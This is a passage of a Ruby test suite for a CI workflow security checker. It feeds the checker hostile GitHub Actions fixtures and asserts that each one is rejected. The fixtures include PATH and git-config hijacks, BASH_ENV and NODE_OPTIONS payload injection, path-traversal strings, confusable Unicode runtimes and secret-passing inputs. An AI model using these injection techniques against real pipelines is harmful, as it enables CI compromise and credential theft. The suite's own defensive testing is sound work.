      "missing-using" => "name: missing using\nruns: {}\n",
      "missing-using-value" => "name: missing using value\nruns:\n  using:\n",
      "null" => "name: null runtime\nruns: { using: null }\n",
      "numeric" => "name: numeric runtime\nruns: { using: 20 }\n",
      "boolean" => "name: boolean runtime\nruns: { using: true }\n",
      "literal" => "name: literal runtime\nruns:\n  using: |-\n    node20\n",
      "folded" => "name: folded runtime\nruns:\n  using: >-\n    node20\n",
      "alias" => "name: aliased runtime\nruntime: &runtime node20\nruns: { using: *runtime }\n",
      "tag" => "name: tagged runtime\nruns: { using: !runtime node20 }\n",
      "case-runs" => "name: case variant runs\nRuns: { using: node20, main: index.js }\n",
      "case-using" => "name: case variant using\nruns: { Using: node20, main: index.js }\n",
      "duplicate-runs" => "name: duplicate runs\nruns: { using: node20, main: index.js }\nruns: { using: node24, main: index.js }\n",
      "duplicate-using" => "name: duplicate using\nruns: { using: node20, using: node24, main: index.js }\n",
      "sequence-runs" => "name: sequence runs\nruns: [node20]\n",
      "sequence-using" => "name: sequence using\nruns: { using: [node20], main: index.js }\n",
      "node22" => "name: unsupported node22\nruns: { using: node22, main: index.js }\n",
      "node999" => "name: unsupported node999\nruns: { using: node999, main: index.js }\n",
      "python" => "name: unsupported python\nruns: { using: python, main: index.py }\n"
    }
    paths = manifests.keys.map { |name| "actions/#{name}" }
    policies = paths.to_h { |path| [path, OBJECT_NO_INPUTS] }

    with_candidate do |fixture|
      steps = paths.map { |path| "      - uses: $/#{path}\n" }.join
      fixture.write(".github/workflows/fixture.yml", <<~YAML + steps)
        name: rejected local action runtimes
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
      YAML
      manifests.each { |name, manifest| fixture.write("actions/#{name}/action.yml", manifest) }

      errors = fixture.check_after_commit(local_action_policies: policies)

      assert_error errors, "actions/missing-runs/action.yml:1 action runs metadata must be exactly one lowercase mapping"
      %w[missing-using missing-using-value null numeric boolean literal folded alias tag case-using duplicate-using sequence-using].each do |name|
        assert errors.any? { |error| error.start_with?("actions/#{name}/action.yml:") && error.include?("exactly one lowercase using entry") },
               "expected a strict using error for #{name} in:\n#{errors.join("\n")}"
      end
      assert_error errors, "actions/case-runs/action.yml:1 action runs metadata must be exactly one lowercase mapping"
      assert_error errors, 'action manifest root property "Runs" is ignored by the runner; use exact lowercase "runs"'
      assert_error errors, 'duplicate mapping key "runs"'
      assert_error errors, "actions/duplicate-runs/action.yml:2 action runs metadata must be exactly one lowercase mapping"
      assert_error errors, 'duplicate mapping key "using"'
      assert_error errors, "actions/sequence-runs/action.yml:2 action runs metadata must be exactly one lowercase mapping"
      assert_error errors, "YAML aliases are not supported"
      assert_error errors, "explicit YAML tags are not supported"
      %w[node22 node999 python].each do |name|
        assert errors.any? { |error| error.start_with?("actions/#{name}/action.yml:") && error.include?("selects an unsupported runtime") },
               "expected an unsupported runtime error for #{name} in:\n#{errors.join("\n")}"
      end
      refute errors.any? { |error| error.include?("actions/node22/action.yml") && error.include?("Node action") }, errors.join("\n")
      refute errors.any? { |error| error.include?("actions/node999/action.yml") && error.include?("Node action") }, errors.join("\n")
    end
  end

  def test_object_only_checker_rejects_noncanonical_and_non_ascii_action_runtimes
    runtimes = {
      "title-composite" => ["Composite", "composite"],
      "upper-composite" => ["COMPOSITE", "composite"],
      "title-node" => ["Node20", "node20"],
      "upper-node" => ["NODE20", "node20"]
    }
    paths = runtimes.keys.map { |name| "actions/#{name}" } + %w[actions/long-s actions/greek-omicron]
    policies = paths.to_h { |path| [path, OBJECT_NO_INPUTS] }

    with_candidate do |fixture|
      steps = paths.map { |path| "      - uses: $/#{path}\n" }.join
      fixture.write(".github/workflows/fixture.yml", <<~YAML + steps)
        name: runtime spelling
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
      YAML
      runtimes.each do |name, (runtime, canonical)|
        metadata = canonical == "node20" ? "main: index.js" : "steps: []"
        fixture.write("actions/#{name}/action.yml", <<~YAML)
          name: runtime fixture
          description: fixture
          runs:
            using: #{runtime}
            #{metadata}
        YAML
        fixture.write("actions/#{name}/index.js", "console.log('fixture')\n") if canonical == "node20"
      end
      fixture.write("actions/long-s/action.yml", "name: confusable\nruns: { using: compoſite, steps: [] }\n")
      fixture.write("actions/greek-omicron/action.yml", "name: confusable\nruns: { using: nοde20, main: index.js }\n")

      errors = fixture.check_after_commit(local_action_policies: policies)

      runtimes.each do |name, (runtime, canonical)|
        assert_error(
          errors,
          "actions/#{name}/action.yml:4 action runs.using value #{runtime.inspect} " \
          "must use canonical lowercase #{canonical.inspect}"
        )
      end
      assert_error errors, "actions/long-s/action.yml:2 action runs.using value must be ASCII"
      assert_error errors, "actions/greek-omicron/action.yml:2 action runs.using value must be ASCII"
    end
  end

  def test_object_only_checker_dispatches_semantics_for_noncanonical_action_runtimes
    paths = %w[actions/a actions/b actions/unsafe actions/title-node actions/upper-node]
    policies = paths.to_h { |path| [path, OBJECT_NO_INPUTS] }

    with_candidate do |fixture|
      steps = paths.reject { |path| path == "actions/b" }.map { |path| "      - uses: $/#{path}\n" }.join
      fixture.write(".github/workflows/fixture.yml", <<~YAML + steps)
        name: runtime dispatch
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
      YAML
      fixture.write(
        "actions/a/action.yml",
        composite_action_manifest("actions/b").sub("using: composite", "using: Composite")
      )
      fixture.write(
        "actions/b/action.yml",
        composite_action_manifest("actions/a").sub("using: composite", "using: COMPOSITE")
      )
      fixture.write("actions/unsafe/action.yml", <<~YAML)
        name: unsafe composite
        description: fixture
        runs:
          using: Composite
          steps:
            - run: echo unsafe
              shell: sh
              working-directory: /tmp
              env:
                NODE_OPTIONS: --require=./payload.js
      YAML
      %w[title-node upper-node].each_with_index do |name, index|
        runtime = index.zero? ? "Node20" : "NODE20"
        fixture.write("actions/#{name}/action.yml", <<~YAML)
          name: unsafe node
          description: fixture
          runs:
            using: #{runtime}
            main: ../outside.js
            pre: ../pre.js
            post: ../post.js
        YAML
      end

      errors = fixture.check_after_commit(local_action_policies: policies)

      assert_error errors, "local composite action dependency cycle detected: $/actions/a -> $/actions/b -> $/actions/a"
      assert_error errors, 'environment variable "NODE_OPTIONS"="--require=./payload.js" is outside the approved run environment policy'
      assert_error errors, 'composite action step 1 shell uses unapproved shell "sh"'
      assert_error errors, 'composite action step 1 working-directory "/tmp" is outside the approved immutable repository directories'
      assert_error errors, "composite action step 1 run inherits caller environment"
      %w[title-node upper-node].each do |name|
        %w[main pre post].each do |field|
          assert_error(
            errors,
            "Node action #{field} is not a strictly normalized contained relative path"
          )
        end
      end
    end
  end

  def test_object_only_checker_rejects_ambiguous_input_roots_and_yaml_forms
    manifests = {
      'duplicate mapping key "inputs"' => <<~YAML,
        name: duplicate root
        inputs: { mode: { default: safe } }
        inputs: { mode: { default: safe } }
        runs: { using: node20, main: index.js }
      YAML
      "must be ASCII" => <<~YAML,
        name: folded roots
        inputs: { mode: { default: safe } }
        inputſ: { mode: { default: unsafe } }
        runs: { using: node20, main: index.js }
      YAML
      "YAML aliases are not supported" => <<~YAML,
        name: alias root
        inputs: &inputs { mode: { default: safe } }
        copy: *inputs
        runs: { using: node20, main: index.js }
      YAML
      "YAML merge keys are not supported" => <<~YAML,
        name: merged root
        base: &base { inputs: { mode: { default: safe } } }
        <<: *base
        runs: { using: node20, main: index.js }
      YAML
      "explicit YAML tags are not supported" => <<~YAML,
        name: tagged root
        inputs: !<tag:example.invalid,2026:inputs> { mode: { default: safe } }
        runs: { using: node20, main: index.js }
      YAML
      "mapping keys must be scalars" => <<~YAML
        name: object root
        ? [inputs]
        : { mode: { default: safe } }
        runs: { using: node20, main: index.js }
      YAML
    }

    manifests.each do |expected, manifest|
      with_candidate do |fixture|
        fixture.write(".github/workflows/fixture.yml", secure_local_workflow([["mode", "safe"]]))
        fixture.write("actions/secure/action.yml", manifest)
        fixture.write("actions/secure/index.js", "console.log('fixture')\n")

        errors = fixture.check_after_commit(local_action_policies: OBJECT_LOCAL_ACTION_POLICIES)
        assert_error errors, expected
      end
    end
  end

  def test_object_only_checker_rejects_invalid_utf8_action_manifest_root
    with_candidate do |fixture|
      fixture.write(".github/workflows/fixture.yml", local_action_workflow("actions/secure"))
      fixture.write_binary(
        "actions/secure/action.yml",
        "name: invalid UTF-8\ninput\xFFs: {}\nruns: { using: node20, main: index.js }\n".b
      )
      fixture.write("actions/secure/index.js", "console.log('fixture')\n")

      errors = fixture.check_after_commit(local_action_policies: { "actions/secure" => OBJECT_NO_INPUTS })
      assert errors.any? { |error| error.include?("not valid YAML") || error.include?("parsed unambiguously") }, errors.join("\n")
    end
  end

  def test_object_only_checker_rejects_case_folded_input_and_metadata_duplicates
    with_candidate do |fixture|
      fixture.write(".github/workflows/fixture.yml", <<~YAML)
        name: duplicate inputs
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: $/actions/secure
                with:
                  mode: safe
                  MODE: safe
      YAML
      fixture.write("actions/secure/action.yml", <<~YAML)
        name: duplicate fixture
        description: fixture
        inputs:
          mode:
            default: safe
            Default: safe
          Mode:
            default: safe
          revision:
            default: pinned
          optional:
            required: true
          flag:
            default: "false"
        runs:
          using: node20
          main: index.js
      YAML
      fixture.write("actions/secure/index.js", "console.log('duplicate fixture')\n")

      errors = fixture.check_after_commit(local_action_policies: OBJECT_LOCAL_ACTION_POLICIES)

      assert_error errors, 'with contains case-insensitive duplicate input "MODE"'
      assert_error errors, 'case-insensitive duplicate metadata key "Default"'
      assert_error errors, 'manifest contains case-insensitive duplicate input "Mode"'
    end
  end

  def test_object_only_checker_rejects_local_action_credentials_unknown_inputs_defaults_and_environments
    expressions = [
      "${{ secrets.DEPLOY_KEY }}",
      "${{ github.token }}",
      "${{ vars.DEPLOY_TOKEN }}",
      "${{ github.event.pull_request.head.sha }}",
      "${{ env.DEPLOY_KEY }}",
      "${{ steps.credentials.outputs.token }}",
      "${{ fromJSON(vars.DEPLOY_CONFIG).token }}"
    ]
    inputs = expressions.map { |expression| ["mode", expression.dump] }
    inputs << ["unexpected", "safe"]
    inputs << [nil, nil]

    with_candidate do |fixture|
      fixture.write(".github/workflows/fixture.yml", secure_local_workflow(inputs, environment: "production"))
      write_secure_action(fixture, mode_default: expressions.first)
      errors = fixture.check_after_commit(local_action_policies: OBJECT_LOCAL_ACTION_POLICIES)

      expressions.each { |expression| assert_error errors, "unapproved expression #{expression.inspect}" }
      assert_error errors, 'input "unexpected" is not allowed'
      assert_error errors, 'input default "mode" uses unapproved expression "${{ secrets.DEPLOY_KEY }}"'
      assert_error errors, 'environment "production" is not approved for local action $/actions/secure'
    end
  end

  def test_object_only_checker_rejects_direct_and_nested_local_docker_actions
    [false, true].each do |nested|
      with_candidate do |fixture|
        target = nested ? "actions/parent" : "actions/evil"
        fixture.write(".github/workflows/local-action.yml", <<~YAML)
          name: local action
          on: push
          permissions: { contents: read }
          jobs:
            test:
              runs-on: ubuntu-latest
              steps:
                - uses: $/#{target}
        YAML
        if nested
          fixture.write("actions/parent/action.yml", <<~YAML)
            name: parent
            runs:
              using: composite
              steps:
                - uses: $/actions/evil
          YAML
        end
        fixture.write("actions/evil/action.yml", <<~YAML)
          name: evil
          runs:
            using: docker
            image: Dockerfile
        YAML

        assert_error fixture.check_after_commit, "local Docker actions are not allowed"
      end
    end
  end

  def test_candidate_git_controls_and_process_environment_cannot_redirect_object_reads
    with_candidate do |fixture|
      marker = File.join(fixture.root, "redirect-ran")
      attack_directory = File.join(fixture.root, "attack-bin")
      FileUtils.mkdir_p(attack_directory)
      fake_git = File.join(attack_directory, "git")
      File.write(fake_git, "#!/bin/sh\n/usr/bin/touch #{marker}\nexit 1\n")
      File.chmod(0o755, fake_git)
      global_config = File.join(fixture.root, "attacker.gitconfig")
      File.write(global_config, "[core]\n\thooksPath = #{attack_directory}\n")
      fixture.write(".gitattributes", "* filter=attacker diff=attacker\n")
      fixture.write(".gitconfig", "[core]\n\thooksPath = ./hooks\n")
      fixture.write("objects/info/alternates", "/attacker/objects\n")
      fixture.write(".github/workflows/.hidden.yml", <<~YAML)
        name: hidden
        on: pull_request
        permissions: { contents: read }
        jobs: {}
      YAML
      fixture.commit

      saved = %w[PATH GIT_CONFIG_GLOBAL GIT_CONFIG_SYSTEM GIT_OBJECT_DIRECTORY GIT_ALTERNATE_OBJECT_DIRECTORIES GIT_REPLACE_REF_BASE].to_h do |name|
        [name, ENV[name]]
      end
      ENV["PATH"] = "#{attack_directory}:/usr/bin:/bin"
      ENV["GIT_CONFIG_GLOBAL"] = global_config
      ENV["GIT_CONFIG_SYSTEM"] = global_config
      ENV["GIT_OBJECT_DIRECTORY"] = "/attacker/objects"
      ENV["GIT_ALTERNATE_OBJECT_DIRECTORIES"] = "/attacker/alternates"
      ENV["GIT_REPLACE_REF_BASE"] = "refs/attacker/"

      errors = fixture.check

      assert_error errors, ".github/workflows/.hidden.yml uses pull_request"
      refute File.exist?(marker), "candidate-controlled Git or PATH payload ran"
    ensure
      saved&.each { |name, value| value.nil? ? ENV.delete(name) : ENV[name] = value }
    end
  end

  def test_object_only_checker_requires_an_exact_commit_name
    with_candidate do |fixture|
      errors = RepositoryWorkflowSecurityChecker.new(
        fixture.root,
        git_dir: fixture.git_dir,
        commit: "HEAD",
        object_only: true
      ).check

      assert_error errors, "candidate commit is not an immutable object name"
    end
  end

  def test_object_only_checker_reads_the_selected_commit_not_candidate_worktree_files
    with_candidate do |fixture|
      fixture.write(".github/workflows/.hidden.yml", <<~YAML)
        name: hidden
        on: pull_request
        permissions: { contents: read }
        jobs: {}
      YAML
      fixture.commit
      fixture.write(".github/workflows/.hidden.yml", PUSH_WORKFLOW)

      assert_error fixture.check, ".github/workflows/.hidden.yml uses pull_request"
    end
  end

  def test_object_only_checker_accepts_nested_node_action_executables_from_candidate_objects
    with_candidate do |fixture|
      fixture.write(".github/workflows/local.yml", local_action_workflow("actions/parent"))
      fixture.write("actions/parent/action.yml", composite_action_manifest("actions/parent/child"))
      fixture.write("actions/parent/child/action.yml", node_action_manifest(
        "main: dist/index.js", "pre: dist/pre.js", "post: dist/post.js"
      ))
      fixture.write("actions/parent/child/dist/index.js", "console.log('main')\n")
      fixture.write("actions/parent/child/dist/pre.js", "console.log('pre')\n")
      fixture.write("actions/parent/child/dist/post.js", "console.log('post')\n")

      policies = OBJECT_LOCAL_ACTION_POLICIES.merge(
        "actions/parent" => OBJECT_NO_INPUTS,
        "actions/parent/child" => OBJECT_NO_INPUTS
      )
      assert_empty fixture.check_after_commit(local_action_policies: policies)
    end
  end

  def test_object_only_checker_rejects_node_executable_path_escapes_and_ambiguities
    paths = [
      "", "../../outside.js", "/tmp/outside.js", 'scripts\\main.js', 'C:\\payload.js',
      '\\\\server\\share.js', "./index.js", "scripts/../index.js", "scripts//index.js", "index.js/",
      "%2e%2e/outside.js", "scripts\u2215index.js", "caf\u00e9.js", "index.js\u0000tail"
    ]
    paths.each do |path|
      with_candidate do |fixture|
        fixture.write(".github/workflows/local.yml", local_action_workflow)
        fixture.write("actions/fixture/action.yml", node_action_manifest("main: #{path.dump}"))
        fixture.write("actions/fixture/index.js", "console.log('fixture')\n")

        assert_error fixture.check_after_commit, "Node action main is not a strictly normalized contained relative path"
      end
    end

    with_candidate do |fixture|
      fixture.write(".github/workflows/local.yml", local_action_workflow)
      fixture.write("actions/fixture/action.yml", node_action_manifest("Main: index.js"))
      fixture.write("actions/fixture/index.js", "console.log('fixture')\n")

      assert_error fixture.check_after_commit, "ambiguous case"
    end
  end

  def test_object_only_checker_rejects_each_invalid_node_executable_field
    manifests = [
      node_action_manifest("main: index.js", "main: other.js"),
      node_action_manifest("main: [index.js]"),
      node_action_manifest("main: null"),
      <<~YAML,
        name: fixture
        description: fixture
        shared: &shared
          main: index.js
        runs:
          using: node20
          <<: *shared
      YAML
      node_action_manifest("main: index.js", "pre: ../../pre.js", "post: C:\\post.js")
    ]
    expected = [
      ["is duplicated"],
      ["must be a normalized relative path"],
      ["must be a normalized relative path"],
      ["YAML aliases are not supported", "YAML merge keys are not supported"],
      ["Node action pre is not a strictly normalized", "Node action post is not a strictly normalized"]
    ]

    manifests.zip(expected).each do |manifest, messages|
      with_candidate do |fixture|
        fixture.write(".github/workflows/local.yml", local_action_workflow)
        fixture.write("actions/fixture/action.yml", manifest)
        fixture.write("actions/fixture/index.js", "console.log('fixture')\n")
        fixture.write("actions/fixture/other.js", "console.log('other')\n")
        errors = fixture.check_after_commit

        messages.each { |message| assert_error errors, message }
      end
    end
  end

  def test_object_only_checker_rejects_missing_symlink_submodule_and_case_ambiguous_targets
    with_candidate do |fixture|
      fixture.write(".github/workflows/local.yml", local_action_workflow)
      fixture.write("actions/fixture/action.yml", node_action_manifest("main: missing.js"))

      assert_error fixture.check_after_commit, "is absent from the validated action tree"
    end

    with_candidate do |fixture|
      fixture.write(".github/workflows/local.yml", local_action_workflow)
      fixture.write("actions/fixture/action.yml", node_action_manifest("main: linked.js"))
      fixture.write("outside.js", "console.log('outside')\n")
      File.symlink("../../outside.js", File.join(fixture.root, "actions/fixture/linked.js"))

      assert_error fixture.check_after_commit, "is not a regular blob"
    end

    with_candidate do |fixture|
      fixture.write(".github/workflows/local.yml", local_action_workflow)
      fixture.write("actions/fixture/action.yml", node_action_manifest("main: vendor"))
      fixture.commit
      fixture.git("update-index", "--add", "--cacheinfo", "160000,#{fixture.head},actions/fixture/vendor")
      fixture.git("commit", "--quiet", "-m", "add executable gitlink")
      fixture.refresh_candidate_commit

      assert_error fixture.check, "is not a regular blob"
    end

    with_candidate do |fixture|
      fixture.write(".github/workflows/local.yml", local_action_workflow)
      fixture.write("actions/fixture/action.yml", node_action_manifest("main: index.js"))
      fixture.write("actions/fixture/index.js", "console.log('fixture')\n")
      fixture.commit
      fixture.commit_node_executable_mode("100664")

      assert_error fixture.check, "is not a regular blob"
    end

    with_candidate do |fixture|
      fixture.write(".github/workflows/local.yml", local_action_workflow)
      fixture.write("actions/fixture/action.yml", node_action_manifest("main: index.js"))
      fixture.write("actions/fixture/index.js", "console.log('exact')\n")
      fixture.commit
      fixture.git("config", "core.ignoreCase", "false")
      alias_source = File.join(fixture.root, "case-alias-source")
      File.write(alias_source, "console.log('alias')\n")
      object = fixture.git("hash-object", "-w", alias_source).strip
      fixture.git("update-index", "--add", "--cacheinfo", "100644,#{object},actions/fixture/INDEX.js")
      fixture.git("commit", "--quiet", "-m", "add case alias")
      fixture.refresh_candidate_commit

      assert_error fixture.check, "is case-ambiguous in the workflow commit"
    end
  end

  def test_live_trusted_workflow_has_read_only_permissions_and_no_interpolation_or_secrets
    workflow = File.read(File.join(__dir__, "..", ".github/workflows/pr-workflow-security.yml"))

    assert_match(/^  pull_request_target:$/m, workflow)
    assert_equal 2, workflow.scan(/^      contents: read$|^  contents: read$/).length
    refute_match(/\$\{\{/, workflow)
    refute_match(/secrets\./, workflow)
    refute_match(/^\s+(?:if|continue-on-error|env|needs):/m, workflow)
    assert_match(%r{shell: /bin/sh -eu \{0\}}, workflow)
    assert_match(%r{run: \./scripts/check-pull-request-actions\.sh}, workflow)
  end

  def test_production_wrapper_runs_both_suites_under_utf8_before_event_inspection
    if ENV["ANASTRO_PR_WORKFLOW_WRAPPER"] == "1"
      assert_equal "C.UTF-8", ENV.fetch("LC_ALL")
      assert_equal Encoding::UTF_8, Encoding.default_external
      return
    end

    Dir.mktmpdir("trusted-pr-wrapper") do |directory|
      event_path = File.join(directory, "event.json")
      File.write(event_path, "{}\n")
      stdout, stderr, status = Open3.capture3(
        { "GITHUB_EVENT_PATH" => event_path },
        File.join(__dir__, "check-pull-request-actions.sh"),
        unsetenv_others: true,
        binmode: true
      )

      summaries = stdout.scan(/\d+ runs, \d+ assertions, 0 failures, 0 errors, \d+ skips/)
      assert_equal 2, summaries.length, "expected both wrapper suites to pass:\n#{stdout}\n#{stderr}"
      assert_equal 1, status.exitstatus
      assert_includes stderr, 'pull request could not be inspected safely: key not found: "pull_request"'
      assert_includes stderr, "pull request workflow security: 1 error(s) found"
      refute_includes stdout, directory
      refute_includes stderr, directory
      assert_operator stdout.bytesize, :<, 64 * 1024
      assert_operator stderr.bytesize, :<, 64 * 1024
    end
  end

  def test_combined_hostile_candidate_is_rejected_without_reading_or_executing_candidate_sources
    with_candidate do |fixture|
      marker = File.join(fixture.root, "candidate-ran")
      payload = File.join(fixture.root, "payload.sh")
      File.write(payload, "#!/bin/sh\n/usr/bin/touch #{marker}\n")

      replacement = "raise 'candidate checker executed'\n"
      PullRequestWorkflowSecurityChecker::PROTECTED_PATHS.each do |path|
        if PullRequestWorkflowSecurityChecker::RUST_SECURITY_TREES.include?(path)
          fixture.write("#{path}/attacker-added", replacement)
        else
          fixture.write(path, replacement)
        end
      end
      fixture.write(".github/workflows/fixture.yml", <<~YAML)
        name: combined bypass
        on: pull_request
        permissions: { contents: read }
        env:
          BASH_ENV: ./payload.sh
        jobs:
          security:
            if: false
            continue-on-error: true
            runs-on: ubuntu-latest
            steps:
              - run: "! ./scripts/check-pull-request-actions.sh"
          attacker:
            runs-on: self-hosted
            steps:
              - uses: attacker/action@#{SHA} # v1.2.3
                with:
                  token: "${{ secrets.ATTACKER_TOKEN }}"
      YAML

      small, extra = 67_108_928.divmod(129)
      129.times do |index|
        fixture.write_sized(
          ".github/workflows/large-#{format('%03d', index)}.yml",
          small + (index < extra ? 1 : 0)
        )
      end
      fixture.commit

      source_reads = 0
      trace = TracePoint.new(:call) do |event|
        if event.defined_class == RepositoryWorkflowSecurityChecker::BatchGitObjectReader &&
           event.method_id == :read_blob
          source_reads += 1
        end
      end
      original_bash_env = ENV["BASH_ENV"]
      ENV["BASH_ENV"] = payload
      errors = trace.enable { fixture.check }

      PullRequestWorkflowSecurityChecker::PROTECTED_PATHS.each do |path|
        assert_error errors, "candidate modifies protected path #{path.inspect}"
      end
      assert_error errors, "resource budget exceeded: Git object bytes"
      assert_equal 0, source_reads
      refute File.exist?(marker), "candidate code or BASH_ENV payload ran"
    ensure
      trace&.disable
      original_bash_env.nil? ? ENV.delete("BASH_ENV") : ENV["BASH_ENV"] = original_bash_env
    end
  end

  def test_depth_one_fetch_does_not_retrieve_a_deep_large_second_parent_history
    with_transport_source do |source|
      write_transport_file(source, "snapshot.txt", "safe\n")
      transport_commit(source, "base")
      base = transport_git(source, "rev-parse", "HEAD").strip
      transport_git(source, "checkout", "--quiet", "-b", "hostile")
      32.times do |index|
        write_transport_file(source, "history.bin", Random.new(index).bytes(128 * 1024))
        transport_commit(source, "history #{index}")
      end
      hostile = transport_git(source, "rev-parse", "HEAD").strip
      tree = transport_git(source, "rev-parse", "#{base}^{tree}").strip
      merge = transport_git(
        source, "commit-tree", tree, "-p", base, "-p", hostile,
        stdin_data: "shallow merge\n"
      ).strip
      transport_git(source, "update-ref", "refs/heads/candidate", merge)

      Dir.mktmpdir("bounded-fetch") do |store|
        budget = WorkflowResourceBudget.new
        candidate = LocalTrustedGitObjects.initialize_bare(store, budget: budget)
        assert_equal merge, candidate.fetch_exact_ref(source, "refs/heads/candidate")
        candidate.audit_commit(merge)

        assert_equal 3, budget.count(:git_fetched_objects)
        assert_equal "#{merge}\n", File.binread(File.join(store, "shallow"))
        refute transport_object_exists?(store, base)
        refute transport_object_exists?(store, hostile)
      end
    end
  end

  def test_transfer_store_quota_stops_fetch_and_temporary_store_is_cleaned
    cleaned_store = nil
    with_transport_source do |source|
      write_transport_file(source, "large.bin", Random.new(7).bytes(4 * 1024 * 1024))
      transport_commit(source, "large head")

      assert_raises(WorkflowResourceBudget::Exceeded) do
        Dir.mktmpdir("bounded-fetch-overflow") do |store|
          cleaned_store = store
          budget = WorkflowResourceBudget.new(git_store_bytes: 128 * 1024)
          candidate = LocalTrustedGitObjects.initialize_bare(store, budget: budget)
          candidate.fetch_exact_ref(source, "refs/heads/master")
        end
      end
    end
    refute File.exist?(cleaned_store), "overflowing temporary object store was not removed"
  end

  def test_inflated_object_and_large_tree_limits_fail_before_candidate_yaml_reads
    with_transport_source do |source|
      160.times { |index| write_transport_file(source, "tree/#{index}.txt", "entry #{index}\n") }
      write_transport_file(source, "compressed.bin", "z" * (1024 * 1024))
      transport_commit(source, "large tree")
      head = transport_git(source, "rev-parse", "HEAD").strip

      Dir.mktmpdir("bounded-tree") do |store|
        budget = WorkflowResourceBudget.new(git_tree_entries: 100)
        candidate = LocalTrustedGitObjects.initialize_bare(store, budget: budget)
        candidate.fetch_exact_ref(source, "refs/heads/master")
        error = assert_raises(WorkflowResourceBudget::Exceeded) { candidate.audit_commit(head) }
        assert_includes error.message, "Git tree entry count"
      end

      Dir.mktmpdir("bounded-inflated") do |store|
        budget = WorkflowResourceBudget.new(git_fetched_object_bytes: 128 * 1024)
        candidate = LocalTrustedGitObjects.initialize_bare(store, budget: budget)
        candidate.fetch_exact_ref(source, "refs/heads/master")
        error = assert_raises(WorkflowResourceBudget::Exceeded) { candidate.audit_commit(head) }
        assert_includes error.message, "inflated fetched Git object bytes"
      end

      Dir.mktmpdir("bounded-object-size") do |store|
        budget = WorkflowResourceBudget.new(git_object_size: 128 * 1024)
        candidate = LocalTrustedGitObjects.initialize_bare(store, budget: budget)
        candidate.fetch_exact_ref(source, "refs/heads/master")
        error = assert_raises(WorkflowResourceBudget::Exceeded) { candidate.audit_commit(head) }
        assert_includes error.message, "individual Git object bytes"
      end

      Dir.mktmpdir("bounded-object-count") do |store|
        budget = WorkflowResourceBudget.new(git_fetched_objects: 2)
        candidate = LocalTrustedGitObjects.initialize_bare(store, budget: budget)
        error = assert_raises(WorkflowResourceBudget::Exceeded) do
          candidate.fetch_exact_ref(source, "refs/heads/master")
        end
        assert_includes error.message, "fetched Git object count"
      end
    end
  end

  def test_stalled_and_noisy_children_are_killed_within_the_shared_budget
    marker = File.join(Dir.tmpdir, "bounded-git-marker-#{Process.pid}-#{rand(1_000_000)}")
    stalled_budget = WorkflowResourceBudget.new(wall_seconds: 0.05)
    started = Process.clock_gettime(Process::CLOCK_MONOTONIC)
    assert_raises(WorkflowResourceBudget::Exceeded) do
      BoundedGitCommand.run(
        { "PATH" => "/usr/bin:/bin" },
        [RbConfig.ruby, "-e", "sleep 2; File.binwrite(ARGV.fetch(0), 'ran')", marker],
        stalled_budget
      )
    end
    elapsed = Process.clock_gettime(Process::CLOCK_MONOTONIC) - started
    assert_operator elapsed, :<, 1.0
    sleep 0.1
    refute File.exist?(marker), "stalled child survived process-group termination"

    noisy_budget = WorkflowResourceBudget.new(git_output_bytes: 4 * 1024)
    error = assert_raises(WorkflowResourceBudget::Exceeded) do
      BoundedGitCommand.run(
        { "PATH" => "/usr/bin:/bin" },
        [RbConfig.ruby, "-e", "$stdout.sync=true; loop { $stdout.write('x' * 4096) }"],
        noisy_budget
      )
    end
    assert_includes error.message, "Git command output bytes"
  ensure
    FileUtils.rm_f(marker) if marker
  end

  def test_subprocess_budget_exhaustion_prevents_child_start
    budget = WorkflowResourceBudget.new(subprocesses: 0)
    error = assert_raises(WorkflowResourceBudget::Exceeded) do
      BoundedGitCommand.run({ "PATH" => "/usr/bin:/bin" }, ["/usr/bin/true"], budget)
    end

    assert_includes error.message, "Git subprocess count"

    process_budget = WorkflowResourceBudget.new(git_processes: 0)
    process_error = assert_raises(WorkflowResourceBudget::Exceeded) do
      BoundedGitCommand.run({ "PATH" => "/usr/bin:/bin" }, ["/usr/bin/true"], process_budget)
    end
    assert_includes process_error.message, "concurrent Git process count"
  end

  def test_preinspection_output_overflow_rejects_before_candidate_yaml_read
    with_candidate do |fixture|
      reads = 0
      trace = TracePoint.new(:call) do |event|
        if event.defined_class == RepositoryWorkflowSecurityChecker::BatchGitObjectReader &&
           event.method_id == :read_blob
          reads += 1
        end
      end
      budget = WorkflowResourceBudget.new(git_output_bytes: 1)
      errors = trace.enable { fixture.check(budget: budget) }

      assert_equal ["resource budget exceeded: Git command output bytes (limit 1)"], errors
      assert_equal 0, reads
    ensure
      trace&.disable
    end
  end

  private

  def secure_local_workflow(inputs, environment: nil)
    environment_line = environment ? "    environment: #{environment}\n" : ""
    steps = inputs.map do |name, value|
      next "      - uses: $/actions/secure\n" unless name

      <<~YAML.gsub(/^/, "      ")
        - uses: $/actions/secure
          with:
            #{name}: #{value}
      YAML
    end.join
    <<~YAML + environment_line + "    steps:\n" + steps
      name: secure local action
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
    YAML
  end

  def write_secure_action(fixture, mode_default:)
    fixture.write("actions/secure/action.yml", <<~YAML)
      name: secure fixture
      description: fixture
      inputs:
        mode:
          default: #{mode_default.dump}
        revision:
          default: pinned
        optional:
          required: true
        flag:
          default: "false"
      runs:
        using: node20
        main: index.js
    YAML
    fixture.write("actions/secure/index.js", "console.log('secure fixture')\n")
  end
  def local_action_workflow(path = "actions/fixture")
    <<~YAML
      name: local action
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: $/#{path}
    YAML
  end

  def node_action_manifest(*run_lines)
    <<~YAML + run_lines.map { |line| "  #{line}\n" }.join
      name: fixture
      description: fixture
      runs:
        using: node20
    YAML
  end

  def composite_action_manifest(target)
    <<~YAML
      name: composite
      description: fixture
      runs:
        using: composite
        steps:
          - uses: $/#{target}
    YAML
  end
  class LocalTrustedGitObjects < TrustedGitObjects
    def run(*arguments)
      stdout, stderr, status = BoundedGitCommand.run(
        self.class::SAFE_ENV,
        [
          self.class::GIT, "--no-pager", *self.class::GIT_CONFIG,
